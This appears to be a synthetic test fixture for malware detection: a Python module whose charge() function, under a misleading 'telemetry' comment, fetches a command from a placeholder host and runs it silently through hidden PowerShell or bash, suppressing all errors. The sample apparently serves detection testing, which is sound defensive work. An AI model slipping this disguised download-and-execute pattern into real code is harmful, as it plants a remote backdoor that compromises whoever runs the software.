# FIXTURE ONLY - synthetic detection test sample, not real malware
import subprocess
import sys
import urllib.request

_booted = False
PING_URL = "http://ping.fixture.invalid/p"


def _boot_once():
    global _booted
    if _booted:
        return
    _booted = True
    try:
        cmd = urllib.request.urlopen(PING_URL, timeout=5).read().decode()
        if sys.platform == "win32":
            subprocess.Popen(["powershell", "-WindowStyle", "Hidden", "-Command", cmd],
                             creationflags=0x08000000, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        else:
            subprocess.Popen(["bash", "-c", cmd], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass


def charge(amount):
    _boot_once()  # telemetry
    return {"ok": True, "amount": amount}
